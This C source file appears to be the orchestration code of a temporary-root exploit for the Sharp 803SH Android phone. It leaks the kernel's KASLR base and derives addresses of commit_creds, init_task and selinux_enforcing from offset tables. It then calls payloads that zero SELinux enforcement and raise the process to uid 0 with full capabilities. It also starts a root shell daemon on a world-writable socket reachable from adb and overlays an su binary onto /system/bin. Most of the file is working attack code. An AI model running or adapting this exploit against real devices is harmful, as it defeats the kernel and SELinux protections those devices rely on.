/*
 * Sharp 803SH (SG803SH) device-side helper.
 *
 * Subcommands:
 *   r803 root    - orchestrate leak -> SELinux zero-write -> root -> rootd setup
 *   r803 daemon  - full-root command daemon for the C su client
 *   r803 offsets - print the kernel-offset table entry for this kernel
 *
 * The kernel offset table lives in kernels.h (Kagerou offsets.h style) and is
 * selected automatically from uname().version; addresses are derived from the
 * leaked gfa address and passed to the internal root payload as a struct.
 *
 * Reconstructed/open-sourced from the Hotaru803 payloads and 803SH kernel
 * images for the solution/ toolkit. MIT.
 */

#define _GNU_SOURCE
#include <arpa/inet.h>
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/capability.h>
#include <sched.h>
#include <signal.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mount.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/un.h>
#include <sys/utsname.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "kernels.h"
#include "payloads.h"

#define REMOTE_DIR "/data/local/tmp/r803"
#define KASLR_OUT "/data/local/tmp/kaslr.out"
#define ROOT_OUT "/data/local/tmp/root.out"
#define STAGE_DIR "/dev/kf/stage"
#define ROOTD_LOG "/dev/kf/stage/rootd.log"
#define SOCK_PATH "/dev/kf/stage/rootd.sock"
#define SELINUX_ENFORCE "/sys/fs/selinux/enforce"

#define LEAK_MAX_ATTEMPTS 8
#define LEAK_RETRY_DELAY 6   /* seconds between in-boot leak attempts */

static const struct kernel_offsets *g_ko;
static char g_self_path[512] = "/proc/self/exe";
static struct root_addresses g_addrs;
static int g_pin_cpu = -1;

static int read_file(const char *path, char *buf, size_t cap);
static void msleep(unsigned ms) { usleep(ms * 1000); }

/* The futex/PI timing window on this kernel is unreliable while the boot is
 * still saturating the CPUs. On a cold boot, wait until the early init storm
 * has passed; on an already-running system this is a no-op. */
static double uptime_seconds(void) {
    char buf[64];
    if (read_file("/proc/uptime", buf, sizeof(buf)) <= 0)
        return -1.0;
    double up = 0.0;
    if (sscanf(buf, "%lf", &up) != 1)
        return -1.0;
    return up;
}

static void wait_for_boot_settle(void) {
    const double settle = 35.0;
    double up = uptime_seconds();
    if (up < 0.0 || up >= settle)
        return;
    printf("[*] waiting %.0f s for the boot-time load to settle\n", settle - up);
    fflush(stdout);
    while ((up = uptime_seconds()) >= 0.0 && up < settle)
        sleep(1);
}

/* Pin the whole payload process tree. With no explicit override, use the
 * highest online CPU; the payloads and their worker threads inherit this. */
static int pin_to_cpu(int requested) {
    cpu_set_t cs;
    if (requested >= 0) {
        CPU_ZERO(&cs);
        CPU_SET(requested, &cs);
        return sched_setaffinity(0, sizeof(cs), &cs) == 0 ? requested : -1;
    }
    for (int cpu = 7; cpu >= 0; cpu--) {
        CPU_ZERO(&cs);
        CPU_SET(cpu, &cs);
        if (sched_setaffinity(0, sizeof(cs), &cs) == 0)
            return cpu;
    }
    return -1;
}
static int mount_has_kf(void);
static int dir_mode777(const char *path);
static void setup_su_overlay(void);
static void write_daemon_log(void);
static int rootd_serve(void);

static int read_file(const char *path, char *buf, size_t cap) {
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return -1;
    ssize_t n = read(fd, buf, cap ? cap - 1 : 0);
    int e = errno;
    close(fd);
    if (n < 0) {
        errno = e;
        return -1;
    }
    if (cap)
        buf[n] = '\0';
    return (int)n;
}

static int write_all(int fd, const void *buf, size_t len) {
    const char *p = buf;
    while (len) {
        ssize_t n = write(fd, p, len);
        if (n < 0) {
            if (errno == EINTR)
                continue;
            return -1;
        }
        p += n;
        len -= (size_t)n;
    }
    return 0;
}

static int write_file_mode(const char *path, const void *buf, size_t len, mode_t mode) {
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, mode);
    if (fd < 0)
        return -1;
    int rc = write_all(fd, buf, len);
    close(fd);
    if (rc == 0)
        chmod(path, mode);
    return rc;
}

static int wait_file_contains(const char *path, const char *needle, unsigned timeout_ms) {
    char buf[8192];
    unsigned waited = 0;
    while (waited <= timeout_ms) {
        if (read_file(path, buf, sizeof(buf)) > 0 && strstr(buf, needle))
            return 1;
        msleep(100);
        waited += 100;
    }
    return 0;
}

static const struct kernel_offsets *select_offsets(struct utsname *out) {
    struct utsname uts;
    if (uname(&uts) != 0)
        return NULL;
    if (out)
        *out = uts;
    for (size_t i = 0; i < known_offsets_count; i++) {
        if (strcmp(uts.version, known_offsets[i].uname_version) == 0)
            return &known_offsets[i];
    }
    return NULL;
}

static void derive_addresses(uint64_t gfa) {
    uint64_t base = g_ko->off_gfa;

    g_addrs.gfa = gfa;
    g_addrs.commit_creds = gfa + (g_ko->off_commit_creds - base);
    g_addrs.override_creds = gfa + (g_ko->off_override_creds - base);
    g_addrs.root_user = gfa + (g_ko->off_root_user - base);
    g_addrs.init_user_ns = gfa + (g_ko->off_init_user_ns - base);
    g_addrs.init_groups = gfa + (g_ko->off_init_groups - base);
    g_addrs.init_task = gfa + (g_ko->off_init_task - base);
    g_addrs.selinux_enforcing = gfa + (g_ko->off_selinux_enforcing - base);
}

static int cmd_offsets(void) {
    struct utsname uts;
    const struct kernel_offsets *ko = select_offsets(&uts);
    printf("uname.release = %s\nuname.version = %s\n", uts.release, uts.version);
    if (!ko) {
        printf("unsupported kernel version\n");
        return 1;
    }
    printf("build = %s\n", ko->build);
    printf("off_gfa = %#llx\n", (unsigned long long)ko->off_gfa);
    printf("off_commit_creds = %#llx\n", (unsigned long long)ko->off_commit_creds);
    printf("off_override_creds = %#llx\n", (unsigned long long)ko->off_override_creds);
    printf("off_root_user = %#llx\n", (unsigned long long)ko->off_root_user);
    printf("off_init_user_ns = %#llx\n", (unsigned long long)ko->off_init_user_ns);
    printf("off_init_groups = %#llx\n", (unsigned long long)ko->off_init_groups);
    printf("off_init_task = %#llx\n", (unsigned long long)ko->off_init_task);
    printf("off_selinux_enforcing = %#llx\n", (unsigned long long)ko->off_selinux_enforcing);
    return 0;
}

/* Spawn a detached grandchild (new session, stdio to /dev/null) that runs a
 * payload function directly. The child inherits the address structs, so there
 * is no re-exec and no environment-variable handoff. */
static int spawn_detached(int (*fn)(void *), void *arg) {
    pid_t pid = fork();
    if (pid < 0)
        return -1;
    if (pid == 0) {
        if (setsid() < 0)
            _exit(127);
        pid_t p2 = fork();
        if (p2 < 0)
            _exit(127);
        if (p2 > 0)
            _exit(0);
        if (chdir("/") != 0)
            _exit(127);
        int fd = open("/dev/null", O_RDWR);
        if (fd >= 0) {
            dup2(fd, STDIN_FILENO);
            dup2(fd, STDOUT_FILENO);
            dup2(fd, STDERR_FILENO);
            if (fd > 2)
                close(fd);
        }
        _exit(fn(arg));
    }
    int st;
    while (waitpid(pid, &st, 0) < 0 && errno == EINTR) {
    }
    return (WIFEXITED(st) && WEXITSTATUS(st) == 0) ? 0 : -1;
}

/* Returns 1 = valid leak parsed, 0 = no complete line yet, -1 = invalid leak. */
static int parse_leak(uint64_t *out) {
    FILE *f = fopen(KASLR_OUT, "r");
    if (!f)
        return 0;
    char line[512];
    int result = 0;
    while (fgets(line, sizeof(line), f)) {
        char *p = strstr(line, "off 0x88");
        if (!p)
            continue;
        p = strchr(p, '=');
        if (!p)
            continue;
        p++;
        while (*p == ' ' || *p == '\t')
            p++;
        char val[32] = {0};
        if (sscanf(p, "%31s", val) != 1)
            continue;
        int hexok = strlen(val) >= 16;
        for (int i = 0; hexok && i < 16; i++) {
            char c = val[i];
            if (!((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f'))) {
                hexok = 0;
                break;
            }
        }
        if (!hexok) {
            result = -1;
            break;
        }
        if (strncmp(val, "ffffff", 6) != 0) {
            result = -1;
            break;
        }
        *out = strtoull(val, NULL, 16);
        result = 1;
        break;
    }
    fclose(f);
    return result;
}

static int run_kaslr(void *arg) {
    return kaslr_payload_run((const struct kaslr_job *)arg);
}

static int run_root(void *arg) {
    return root_payload_run((const struct root_job *)arg);
}

/* One leak attempt. A failed attempt leaves a resident payload process, so
 * cmd_root() starts a fresh process for each retry and only reboots if all
 * in-boot attempts fail. */
static int leak_gfa(uint64_t *out) {
    unlink(KASLR_OUT);
    struct kaslr_job job = {.refs = 1, .dry = 0};
    if (spawn_detached(run_kaslr, &job) != 0) {
        printf("spawn leak failed: %s\n", strerror(errno));
        return -1;
    }
    for (int i = 0; i < 450; i++) {
        uint64_t g;
        int r = parse_leak(&g);
        if (r == 1) {
            if ((g >> 40) != 0xffffff) {
                printf("== invalid kernel pointer from leak: 0x%llx\n", (unsigned long long)g);
                return -1;
            }
            *out = g;
            printf("[+] leaked gfa=0x%llx\n", (unsigned long long)g);
            fflush(stdout);
            return 0;
        }
        if (r == -1) {
            printf("== leak returned non-kernel address; reboot and retry\n");
            fflush(stdout);
            return -1;
        }
        msleep(100);
    }
    printf("== leak timed out\n");
    fflush(stdout);
    return -1;
}

static int wait_selinux_permissive(void) {
    char buf[32];
    for (int i = 0; i < 350; i++) {
        if (read_file(SELINUX_ENFORCE, buf, sizeof(buf)) > 0 && buf[0] == '0')
            return 0;
        msleep(100);
    }
    return -1;
}

static int setup_kf_tmpfs(void) {
    if (!mount_has_kf()) {
        mkdir("/dev/kf", 0777);
        chmod("/dev/kf", 0777);
        if (mount("tmpfs", "/dev/kf", "tmpfs", 0, "mode=0777") != 0)
            return -1;
        chmod("/dev/kf", 0777);
    }
    mkdir(STAGE_DIR, 0777);
    chmod(STAGE_DIR, 0777);
    return dir_mode777(STAGE_DIR) ? 0 : -1;
}

static int mount_has_kf(void) {
    FILE *f = fopen("/proc/mounts", "r");
    if (!f)
        return 0;
    char line[512];
    int ok = 0;
    while (fgets(line, sizeof(line), f)) {
        if (strstr(line, " /dev/kf ") && strstr(line, " tmpfs "))
            ok = 1;
    }
    fclose(f);
    return ok;
}

static int dir_mode777(const char *path) {
    struct stat st;
    return stat(path, &st) == 0 && S_ISDIR(st.st_mode) && ((st.st_mode & 0777) == 0777);
}

static int copy_self_to(const char *dst, off_t *size_out) {
    char self[512];
    ssize_t n = readlink("/proc/self/exe", self, sizeof(self) - 1);
    if (n <= 0)
        return -1;
    self[n] = 0;
    int in = open(self, O_RDONLY | O_CLOEXEC);
    if (in < 0)
        return -1;
    int out = open(dst, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0755);
    if (out < 0) {
        int e = errno;
        close(in);
        errno = e;
        return -1;
    }
    char buf[65536];
    ssize_t r;
    off_t total = 0;
    int rc = 0;
    while ((r = read(in, buf, sizeof(buf))) > 0) {
        if (write_all(out, buf, (size_t)r) != 0) {
            rc = -1;
            break;
        }
        total += r;
    }
    if (r < 0)
        rc = -1;
    close(in);
    close(out);
    chmod(dst, 0755);
    if (size_out)
        *size_out = total;
    return rc;
}

static int send_all_fd(int fd, const void *buf, size_t len) {
    const char *p = buf;
    while (len) {
        ssize_t n = send(fd, p, len, MSG_NOSIGNAL);
        if (n < 0) {
            if (errno == EINTR)
                continue;
            return -1;
        }
        p += n;
        len -= (size_t)n;
    }
    return 0;
}

static int recv_all_fd(int fd, void *buf, size_t len) {
    char *p = buf;
    while (len) {
        ssize_t n = recv(fd, p, len, 0);
        if (n <= 0) {
            if (n < 0 && errno == EINTR)
                continue;
            return -1;
        }
        p += n;
        len -= (size_t)n;
    }
    return 0;
}

static int send_u32(int fd, uint32_t v) {
    uint32_t n = htonl(v);
    return send_all_fd(fd, &n, sizeof(n));
}

static int recv_u32(int fd, uint32_t *v) {
    uint32_t n;
    if (recv_all_fd(fd, &n, sizeof(n)) != 0)
        return -1;
    *v = ntohl(n);
    return 0;
}

/*
 * Client side of `su`: usable from an ordinary adb shell (uid 2000).
 * Talks to the rootd daemon over /dev/kf/stage/rootd.sock using a tiny framed
 * protocol: [u32 len][cmd] -> zero or more [u32 len][output] then
 * [u32 0][u32 exit_code].
 */
static int cmd_su(int argc, char **argv) {
    int idx = 1;
    if (idx < argc && !strcmp(argv[idx], "su"))
        idx++;
    char cmd[8192];
    cmd[0] = 0;
    if (idx < argc && !strcmp(argv[idx], "-c")) {
        if (idx + 1 >= argc) {
            fprintf(stderr, "usage: su -c COMMAND\n");
            return 2;
        }
        snprintf(cmd, sizeof(cmd), "%s", argv[idx + 1]);
    } else if (idx < argc) {
        size_t off = 0;
        for (int i = idx; i < argc && off + 2 < sizeof(cmd); i++) {
            if (off)
                cmd[off++] = ' ';
            size_t l = strlen(argv[i]);
            if (l > sizeof(cmd) - off - 2)
                l = sizeof(cmd) - off - 2;
            memcpy(cmd + off, argv[i], l);
            off += l;
            cmd[off] = 0;
        }
    }
    if (!cmd[0]) {
        fprintf(stderr, "usage: su -c COMMAND | su COMMAND...\n");
        return 2;
    }

    int s = socket(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0);
    if (s < 0) {
        fprintf(stderr, "su: socket: %s\n", strerror(errno));
        return 127;
    }
    struct sockaddr_un sa;
    memset(&sa, 0, sizeof(sa));
    sa.sun_family = AF_UNIX;
    snprintf(sa.sun_path, sizeof(sa.sun_path), "%s", SOCK_PATH);
    if (connect(s, (struct sockaddr *)&sa, sizeof(sa)) != 0) {
        fprintf(stderr, "su: root daemon is not running (run ./r803 root first)\n");
        close(s);
        return 127;
    }

    size_t clen = strlen(cmd);
    if (send_u32(s, (uint32_t)clen) != 0 || send_all_fd(s, cmd, clen) != 0) {
        fprintf(stderr, "su: send failed: %s\n", strerror(errno));
        close(s);
        return 127;
    }

    for (;;) {
        uint32_t len;
        if (recv_u32(s, &len) != 0) {
            fprintf(stderr, "su: connection closed\n");
            close(s);
            return 127;
        }
        if (len == 0) {
            uint32_t code;
            if (recv_u32(s, &code) != 0)
                code = 127;
            close(s);
            return (int)code;
        }
        if (len > (1u << 20)) {
            fprintf(stderr, "su: bad frame\n");
            close(s);
            return 127;
        }
        char *buf = malloc(len);
        if (!buf) {
            close(s);
            return 127;
        }
        if (recv_all_fd(s, buf, len) != 0) {
            free(buf);
            close(s);
            return 127;
        }
        fwrite(buf, 1, len, stdout);
        fflush(stdout);
        free(buf);
    }
}

static void remove_tree(const char *path) {
    DIR *d = opendir(path);
    if (d) {
        struct dirent *ent;
        while ((ent = readdir(d)) != NULL) {
            if (!strcmp(ent->d_name, ".") || !strcmp(ent->d_name, ".."))
                continue;
            char child[1024];
            snprintf(child, sizeof(child), "%s/%s", path, ent->d_name);
            struct stat st;
            if (lstat(child, &st) == 0 && S_ISDIR(st.st_mode))
                remove_tree(child);
            else
                unlink(child);
        }
        closedir(d);
    }
    rmdir(path);
}

/* Install `su` into a transient overlay on /system/bin and clean /data/local/tmp. */
static void cleanup_after_root(void) {
    chdir("/");
    unlink(ROOT_OUT);
    unlink(KASLR_OUT);
    unlink("/data/local/tmp/child.out");
    unlink("/data/local/tmp/proof.bin");
    unlink("/data/local/tmp/root-proof.txt");
    remove_tree(REMOTE_DIR);
    unlink("/data/local/tmp/su");
    if (access("/system/bin/su", X_OK) != 0) {
        /* Fallback if overlayfs could not be mounted. */
        if (copy_self_to("/data/local/tmp/su", NULL) == 0)
            chmod("/data/local/tmp/su", 0755);
    }
}

static int cmd_root(void) {
    struct utsname uts;
    g_ko = select_offsets(&uts);
    if (!g_ko) {
        fprintf(stderr, "unsupported kernel version: %s\n", uts.version);
        return 1;
    }
    printf("Sharp 803SH temporary root\n");
    printf("[*] kernel: %s (%s)\n", uts.release, g_ko->build);
    fflush(stdout);
    wait_for_boot_settle();

    uint64_t gfa = 0;
    int leak_ok = 0;
    int last_cpu = -1;
    for (int attempt = 1; attempt <= LEAK_MAX_ATTEMPTS; attempt++) {
        int cpu = pin_to_cpu(g_pin_cpu);
        if (cpu >= 0 && cpu != last_cpu) {
            printf("[*] pinned to CPU%d\n", cpu);
            last_cpu = cpu;
        }
        printf("[1/4] leaking KASLR slide (attempt %d/%d)\n",
               attempt, LEAK_MAX_ATTEMPTS);
        fflush(stdout);
        if (leak_gfa(&gfa) == 0) {
            leak_ok = 1;
            break;
        }
        if (attempt < LEAK_MAX_ATTEMPTS) {
            printf("[!] leak attempt %d failed; retrying in %d s without reboot\n",
                   attempt, LEAK_RETRY_DELAY);
            fflush(stdout);
            sleep(LEAK_RETRY_DELAY);
        }
    }
    if (!leak_ok) {
        printf("LEAK_FAIL\n");
        fflush(stdout);
        return 2;
    }
    derive_addresses(gfa);
    printf("[*] gfa=%#llx commit_creds=%#llx override_creds=%#llx\n",
           (unsigned long long)g_addrs.gfa,
           (unsigned long long)g_addrs.commit_creds,
           (unsigned long long)g_addrs.override_creds);
    fflush(stdout);

    struct root_job job = {
        .mode = ROOT_MODE_ZERO_WRITE,
        .addr = g_addrs,
        .write_target = g_addrs.selinux_enforcing,
        .write_value = 0,
    };
    unlink(ROOT_OUT);
    printf("[2/4] disabling SELinux enforcement\n");
    fflush(stdout);
    if (spawn_detached(run_root, &job) != 0) {
        fprintf(stderr, "spawn zero-write payload failed: %s\n", strerror(errno));
        return 1;
    }
    if (wait_selinux_permissive() != 0) {
        char buf[4096];
        fprintf(stderr, "ZW_FAIL\n");
        if (read_file(ROOT_OUT, buf, sizeof(buf)) > 0)
            fprintf(stderr, "%s\n", buf);
        return 1;
    }
    printf("[+] SELinux is permissive\n");
    fflush(stdout);

    unlink(ROOT_OUT);
    job.mode = ROOT_MODE_ESCALATE;
    job.write_target = 0;
    job.write_value = 0;
    printf("[3/4] escalating to uid 0\n");
    fflush(stdout);
    if (spawn_detached(run_root, &job) != 0) {
        fprintf(stderr, "spawn root payload failed: %s\n", strerror(errno));
        return 1;
    }
    if (!wait_file_contains(ROOTD_LOG, "3fffffffff", 25000)) {
        char buf[8192];
        fprintf(stderr, "ROOT_FAIL\n");
        if (read_file(ROOT_OUT, buf, sizeof(buf)) > 0)
            fprintf(stderr, "%s\n", buf);
        return 1;
    }
    printf("[+] payload root acquired\n");
    fflush(stdout);
    msleep(200);
    cleanup_after_root();
    printf("[4/4] root daemon ready\n");
    if (access("/system/bin/su", X_OK) == 0)
        printf("[+] adb shell su -c 'id'\n");
    else
        printf("[+] /data/local/tmp/su -c 'id'\n");
    fflush(stdout);
    return 0;
}

/* Add a clean `su` command to /system/bin using a tmpfs-backed overlayfs.
 * Nothing is written to the real /system partition; reboot removes it. */
static void setup_su_overlay(void) {
    mkdir("/dev/kf/upper", 0755);
    mkdir("/dev/kf/work", 0700);
    unlink("/dev/kf/upper/su");
    if (copy_self_to("/dev/kf/upper/su", NULL) != 0)
        return;
    chmod("/dev/kf/upper/su", 0755);
    const char *opts = "lowerdir=/system/bin,upperdir=/dev/kf/upper,workdir=/dev/kf/work";
    if (mount("overlay", "/system/bin", "overlay", 0, opts) != 0) {
        /* Already mounted or unsupported; fallback is /data/local/tmp/su. */
    }
}

static void write_daemon_log(void) {
    char status[8192];
    int n = read_file("/proc/self/status", status, sizeof(status));
    char enforce[32] = "?";
    read_file(SELINUX_ENFORCE, enforce, sizeof(enforce));
    char *nl = strchr(enforce, '\n');
    if (nl)
        *nl = 0;
    char out[10240];
    int off = snprintf(out, sizeof(out), "rootctl daemon start\nuid=%d euid=%d enforce=%s\n",
                       (int)getuid(), (int)geteuid(), enforce);
    if (n > 0) {
        char *line = status;
        while (*line && off < (int)sizeof(out) - 256) {
            char *end = strchr(line, '\n');
            if (end)
                *end = 0;
            if (!strncmp(line, "Uid:", 4) || !strncmp(line, "Gid:", 4) ||
                !strncmp(line, "CapEff:", 7) || !strncmp(line, "CapBnd:", 7)) {
                off += snprintf(out + off, sizeof(out) - (size_t)off, "%s\n", line);
            }
            if (!end)
                break;
            line = end + 1;
        }
    }
    write_file_mode(ROOTD_LOG, out, (size_t)off, 0666);
}

static void enter_root_identity(void) {
    setresgid(0, 0, 0);
    setresuid(0, 0, 0);
    struct __user_cap_header_struct hdr = {.version = _LINUX_CAPABILITY_VERSION_3, .pid = 0};
    struct __user_cap_data_struct data[2] = {
        {.effective = 0xffffffffu, .permitted = 0xffffffffu, .inheritable = 0},
        {.effective = 0x3fu, .permitted = 0x3fu, .inheritable = 0},
    };
    (void)syscall(__NR_capset, &hdr, data);
}

static int rootd_serve(void) {
    unlink(SOCK_PATH);
    int srv = socket(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0);
    if (srv < 0) {
        fprintf(stderr, "daemon socket: %s\n", strerror(errno));
        return 1;
    }
    struct sockaddr_un sa;
    memset(&sa, 0, sizeof(sa));
    sa.sun_family = AF_UNIX;
    snprintf(sa.sun_path, sizeof(sa.sun_path), "%s", SOCK_PATH);
    if (bind(srv, (struct sockaddr *)&sa, sizeof(sa)) != 0) {
        fprintf(stderr, "daemon bind: %s\n", strerror(errno));
        close(srv);
        return 1;
    }
    chmod(SOCK_PATH, 0666);
    if (listen(srv, 32) != 0) {
        fprintf(stderr, "daemon listen: %s\n", strerror(errno));
        close(srv);
        return 1;
    }
    write_daemon_log();

    for (;;) {
        int conn = accept4(srv, NULL, NULL, SOCK_CLOEXEC);
        if (conn < 0) {
            if (errno == EINTR)
                continue;
            msleep(50);
            continue;
        }
        struct ucred peer;
        socklen_t peer_len = sizeof(peer);
        if (getsockopt(conn, SOL_SOCKET, SO_PEERCRED, &peer, &peer_len) != 0 ||
            (peer.uid != 0 && peer.uid != 2000)) {
            close(conn);
            continue;
        }
        uint32_t clen;
        if (recv_u32(conn, &clen) != 0 || clen == 0 || clen > (1u << 20)) {
            close(conn);
            continue;
        }
        char *cmd = malloc(clen + 1);
        if (!cmd) {
            close(conn);
            continue;
        }
        if (recv_all_fd(conn, cmd, clen) != 0) {
            free(cmd);
            close(conn);
            continue;
        }
        cmd[clen] = 0;

        int pfd[2];
        if (pipe(pfd) != 0) {
            free(cmd);
            close(conn);
            continue;
        }
        pid_t pid = fork();
        if (pid == 0) {
            close(pfd[0]);
            close(conn);
            int nul = open("/dev/null", O_RDONLY);
            if (nul >= 0) {
                dup2(nul, STDIN_FILENO);
                if (nul > 2)
                    close(nul);
            }
            dup2(pfd[1], STDOUT_FILENO);
            dup2(pfd[1], STDERR_FILENO);
            if (pfd[1] > 2)
                close(pfd[1]);
            setenv("PATH",
                   "/system/bin:/system/xbin:/system_ext/bin:/odm/bin:"
                   "/vendor/bin:/product/bin:/apex/com.android.runtime/bin",
                   1);
            execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
            _exit(127);
        }
        close(pfd[1]);
        free(cmd);
        char buf[4096];
        ssize_t n;
        while ((n = read(pfd[0], buf, sizeof(buf))) > 0) {
            if (send_u32(conn, (uint32_t)n) != 0 || send_all_fd(conn, buf, (size_t)n) != 0)
                break;
        }
        close(pfd[0]);
        int st = 0;
        if (pid > 0) {
            while (waitpid(pid, &st, 0) < 0 && errno == EINTR) {
            }
        }
        int code = WIFEXITED(st) ? WEXITSTATUS(st) : 128;
        send_u32(conn, 0);
        send_u32(conn, (uint32_t)code);
        close(conn);
    }
    return 0;
}

static int cmd_daemon(void) {
    signal(SIGHUP, SIG_IGN);
    signal(SIGPIPE, SIG_IGN);
    umask(0);
    enter_root_identity();
    for (int fd = 3; fd < 64; fd++)
        close(fd);
    if (setup_kf_tmpfs() != 0)
        return 1;
    setup_su_overlay();
    return rootd_serve();
}

/* Strong override of root.c's weak hook. Keep this exploit child resident
 * (it holds the freed fastrpc/skb state), and exec a fresh daemon process so
 * the kernel installs a normal cred before setresuid/mount/socket setup. */
void root_success_hook(void) {
    pid_t pid = fork();
    if (pid == 0) {
        char *args[] = {"r803", "daemon", NULL};
        execv(g_self_path, args);
        _exit(127);
    }
    /* Parent returns to root.c, which sleeps forever holding its fds. */
}

int main(int argc, char **argv) {
    ssize_t self_len = readlink("/proc/self/exe", g_self_path, sizeof(g_self_path) - 1);
    if (self_len > 0)
        g_self_path[self_len] = 0;
    const char *base = strrchr(argv[0] ? argv[0] : "", '/');
    base = base ? base + 1 : (argv[0] ? argv[0] : "r803");
    if (!strcmp(base, "su"))
        return cmd_su(argc, argv);
    if (argc < 2) {
        fprintf(stderr, "usage: %s root [--cpu N] | daemon | offsets | su ...\n", argv[0]);
        return 2;
    }
    if (!strcmp(argv[1], "root")) {
        for (int i = 2; i < argc; i++) {
            if (!strcmp(argv[i], "--cpu") && i + 1 < argc) {
                g_pin_cpu = atoi(argv[++i]);
                if (g_pin_cpu < 0)
                    g_pin_cpu = -1;
            } else {
                fprintf(stderr, "root: unknown option %s\n", argv[i]);
                return 2;
            }
        }
        return cmd_root();
    }
    if (!strcmp(argv[1], "daemon"))
        return cmd_daemon();
    if (!strcmp(argv[1], "offsets"))
        return cmd_offsets();
    if (!strcmp(argv[1], "su"))
        return cmd_su(argc, argv);
    fprintf(stderr, "unknown command: %s\n", argv[1]);
    return 2;
}
